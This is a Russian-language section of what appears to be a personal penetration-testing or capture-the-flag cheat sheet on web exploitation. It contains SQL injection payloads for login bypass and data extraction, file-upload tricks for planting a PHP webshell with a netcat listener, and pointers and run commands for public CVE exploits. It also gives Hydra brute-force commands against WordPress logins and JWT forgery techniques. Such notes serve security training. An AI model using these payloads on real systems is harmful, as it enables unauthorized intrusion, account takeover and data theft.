# 2. Web Exploitation

## SQL Injection

Базовый auth bypass:
```sql
' OR 1=1--
```

UNION-based извлечение схемы/данных (пример из практики, 10 колонок):
```
search=1337'union+select+1,2,3,(select+group_concat(table_name)+from+information_schema.tables+where+table_schema='<db>'),5,6,7,8,9,10--+-
search=1337'union+select+1,2,3,(select+*+from+<table>),5,6,7,8,9,10--+-
```

Методология:
1. Найти уязвимый параметр (ошибка СУБД / разница в ответе на `'`).
2. Определить число колонок (`ORDER BY N--` или `UNION SELECT NULL,...`).
3. Найти отображаемую колонку → туда подставлять подзапросы.
4. `information_schema.tables` → список таблиц → `information_schema.columns`
   → имена колонок → извлечение данных.

Полный справочник синтаксиса под разные СУБД:
[PortSwigger SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

## File Upload → RCE
Типичный обход фильтра расширений (перехват запроса в Burp и переименование
payload'а):
```
shell.php  →  shell.phar / shell.php.jpg / shell.jpg.phar  (в зависимости от того,
                как сервер определяет тип файла)
```
Воркфлоу: перехватить запрос загрузки в Burp Suite → подменить
имя/контент-тайп → отправить → запустить листенер → обратиться к
загруженному файлу напрямую по URL.
```bash
nc -lnvp 9001
```

## Известные CVE, которые встречались
- **Pluck CMS 4.7.13** — authenticated file upload RCE (CVE-2020-29607).
  PoC: `github.com/estebanzarate/CVE-2020-29607-...` или
  `github.com/Hacker5preme/Exploits/tree/main/CVE-2020-29607-Exploit`
  ```bash
  python3 exploit.py <target> 80 <password> /app/pluck-4.7.13
  ```
- **osCommerce 2.3.4** — публичный RCE-эксплойт (искать по версии на
  exploit-db).
- **Umbraco CMS** — authenticated RCE через backoffice:
  `github.com/noraj/Umbraco-RCE`
- **WordPress** — брут логина (`wpscan`/`hydra`), уязвимая тема/плагин
  (например уязвимый `archive.php` в кастомной теме — читать исходники
  темы на предмет `include`/`eval` по пользовательскому вводу).

## Auth bypass / логика на клиенте
Если при вводе неверных кредов запрос на сервер не уходит — проверка идёт
на клиенте (JS). Смотреть исходный код / DevTools — креды либо захардкожены,
либо сравнение видно в коде.

## Brute force веб-форм (Hydra)
```bash
hydra -L <userlist> -p <single_pass> <target> http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PWD^:Invalid username" -t 10

hydra -l <user> -P <wordlist> <target> http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PWD^:<failure_string>" -t 30
```
`<failure_string>` — уникальная подстрока, которая встречается в ответе
ТОЛЬКО при неудачном логине (отличать от успешного редиректа).

## JWT / токены
Если приложение использует JWT — проверять `alg: none`, слабый секрет
(brute force через `jwt_tool`/`hashcat -m 16500`), подмену payload'а
(например, роли `admin: false → true`) и пересборку токена вручную.
